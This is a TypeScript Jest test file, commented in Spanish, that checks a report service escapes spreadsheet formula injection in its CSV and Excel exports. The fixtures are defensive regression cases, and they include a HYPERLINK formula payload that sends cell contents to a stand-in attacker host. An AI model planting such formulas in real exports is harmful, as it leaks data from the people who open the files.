import * as ExcelJS from 'exceljs';
import { ReportFormatterService } from './report-formatter.service';

// Un nombreComprador como =HYPERLINK("http://atacante/?x="&A2,"Ver") se exportaba intacto y la
// hoja de calculo lo ejecutaba al abrir el reporte (V-15).
const FILAS = [
  { comprador: '=HYPERLINK("http://atacante.invalid/?x="&A2,"Ver")', personas: 1, monto: -5 },
  { comprador: '+1+1', personas: 2, monto: 0 },
  { comprador: '-2+3', personas: 3, monto: 10.5 },
  { comprador: '@SUM(A1:A2)', personas: 4, monto: 1 },
  { comprador: '\t=1+1', personas: 5, monto: 1 },
  { comprador: '\r=1+1', personas: 6, monto: 1 },
  { comprador: 'Juan Perez', personas: 7, monto: 1 },
];

const ESPERADOS = [
  `'=HYPERLINK("http://atacante.invalid/?x="&A2,"Ver")`,
  "'+1+1",
  "'-2+3",
  "'@SUM(A1:A2)",
  "'\t=1+1",
  "'\r=1+1",
  'Juan Perez',
];

describe('ReportFormatterService (inyeccion de formulas)', () => {
  const servicio = new ReportFormatterService();

  it('CSV: antepone un apostrofo a los textos que empiezan por = + - @ tab o CR', async () => {
    const csv = (await servicio.generarCsv(FILAS)).toString();

    expect(csv).toContain(`"'=HYPERLINK(""http://atacante.invalid/?x=""&A2,""Ver"")"`);
    expect(csv).toContain(`"'+1+1"`);
    expect(csv).toContain(`"'-2+3"`);
    expect(csv).toContain(`"'@SUM(A1:A2)"`);
    expect(csv).toContain(`"'\t=1+1"`);
    expect(csv).toContain(`"'\r=1+1"`);
    expect(csv).toContain('"Juan Perez"');
    expect(csv).not.toMatch(/(^|,)"[=+\-@]/m);
  });

  it('CSV: no toca los numeros negativos', async () => {
    const csv = (await servicio.generarCsv(FILAS)).toString();

    // json2csv usa el fin de linea del SO (\r\n en Windows).
    expect(csv.split(/\r?\n/)[1]).toMatch(/,1,-5$/);
  });

  it('Excel: neutraliza los textos y deja los numeros como numeros', async () => {
    const buffer = await servicio.generarExcel(FILAS, 'Ventas');
    const workbook = new ExcelJS.Workbook();
    // Los tipos de exceljs declaran su propio Buffer (ArrayBuffer), incompatible con el de Node.
    await workbook.xlsx.load(buffer as unknown as ExcelJS.Buffer);
    const hoja = workbook.getWorksheet('Ventas')!;

    const compradores = FILAS.map((_, i) => hoja.getRow(i + 2).getCell(1).value);
    // El XML del xlsx normaliza \r a \n al releerlo; lo que importa es el apostrofo inicial.
    expect(compradores).toEqual(ESPERADOS.map((e) => e.replace('\r', '\n')));
    expect(hoja.getRow(2).getCell(3).value).toBe(-5);
  });
});
